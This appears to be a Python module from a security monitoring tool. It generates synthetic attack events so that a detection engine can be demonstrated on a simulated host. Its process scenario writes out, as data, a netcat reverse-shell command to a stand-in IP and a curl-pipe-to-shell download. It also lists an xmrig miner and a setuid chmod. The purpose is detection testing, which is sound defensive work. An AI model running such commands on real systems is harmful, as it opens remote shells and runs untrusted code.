"""Synthetic detection events for the local PC-06 demonstration."""

import time

from ..models.detection import Batch
from ..repositories import database
from ..ingestion.records import event_records
from .detection_engine import analyze

SIMULATION_AGENT_ID = "simulated-pc-06"
SIMULATION_HOSTNAME = "PC-06"
SIMULATED_ATTACKER_IP = "192.0.2.123"
SIMULATED_TARGET_IP = "172.16.20.3"
SIMULATION_INTERVAL_SECONDS = 300

_SCENARIOS = (
    {
        "name": "SSH password guessing",
        "technique": "T1110.001 - Password Guessing",
        "events": tuple(
            (
                "log",
                f"Failed password for demo-user-{attempt} from {SIMULATED_ATTACKER_IP} port {2200 + attempt} ssh2",
                {},
            )
            for attempt in range(1, 6)
        ),
    },
    {
        "name": "Suspicious privileged access",
        "technique": "T1021.004 - SSH / T1548.003 - Sudo and Sudo Caching",
        "events": (
            (
                "log",
                f"Accepted publickey for root from {SIMULATED_ATTACKER_IP} port 2222 ssh2",
                {},
            ),
            (
                "log",
                "sudo: demo-user : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/id",
                {},
            ),
        ),
    },
    {
        "name": "Critical file changes",
        "technique": "T1098 - Account Manipulation",
        "events": (
            ("fim", "modified: /etc/shadow", {"file_path": "/etc/shadow", "change_type": "modified"}),
            ("fim", "created: /etc/sudoers", {"file_path": "/etc/sudoers", "change_type": "created"}),
        ),
    },
    {
        "name": "Suspicious process behavior",
        "technique": "T1059 - Command and Scripting Interpreter",
        "events": (
            ("process", "nc -e /bin/sh 192.0.2.123 4444", {"process_name": "nc"}),
            ("process", "curl https://example.invalid/demo.sh | sh", {"process_name": "sh"}),
        ),
    },
    {
        "name": "Persistence and resource abuse",
        "technique": "T1548.001 - Setuid and Setgid / T1496 - Resource Hijacking",
        "events": (
            ("process", "chmod 4755 /tmp/demo-helper", {"process_name": "chmod"}),
            ("process", "xmrig --donate-level=0", {"process_name": "xmrig"}),
        ),
    },
)


def build_simulated_batch(
    scenario_index: int, now: float | None = None
) -> tuple[Batch, str]:
    scenario = _SCENARIOS[scenario_index % len(_SCENARIOS)]
    timestamp = time.time() if now is None else now
    metadata = (
        f"SIMULATION ONLY | Scenario: {scenario['name']} | ATT&CK: {scenario['technique']} "
        f"| Attacker: {SIMULATED_ATTACKER_IP} | Target: {SIMULATION_HOSTNAME} "
        f"({SIMULATED_TARGET_IP})"
    )
    events = []
    for index, (source, message, fields) in enumerate(scenario["events"]):
        log = (
            f"{message} | {metadata}"
            if source == "fim"
            else f"{metadata} | {message}"
        )
        events.append(
            {
                "source": source,
                "source_type": source,
                "log": log,
                "event_time": timestamp + index,
                "event_id": f"SIM-PC06-{scenario_index}-{index}",
                "src_ip": SIMULATED_ATTACKER_IP,
                "dst_ip": SIMULATED_TARGET_IP,
                "raw_event": {"simulation_only": True, "scenario": scenario["name"]},
                **fields,
            }
        )
    return (
        Batch(
            agent_id=SIMULATION_AGENT_ID,
            hostname=SIMULATION_HOSTNAME,
            events=events,
        ),
        scenario["name"],
    )


def run_simulated_attack_cycle(
    scenario_index: int, now: float | None = None
) -> dict[str, str | int]:
    batch, scenario_name = build_simulated_batch(scenario_index, now)
    database.touch_agent(batch.agent_id, batch.hostname)
    database.save_ingested_events(event_records(batch))
    alert_count = sum(
        analyze(batch, event, alert_sink=database.save_alert)
        for event in batch.events
    )
    return {
        "scenario": scenario_name,
        "events": len(batch.events),
        "alerts": alert_count,
        "target": f"{SIMULATION_HOSTNAME} ({SIMULATED_TARGET_IP})",
    }


def scenario_count() -> int:
    return len(_SCENARIOS)
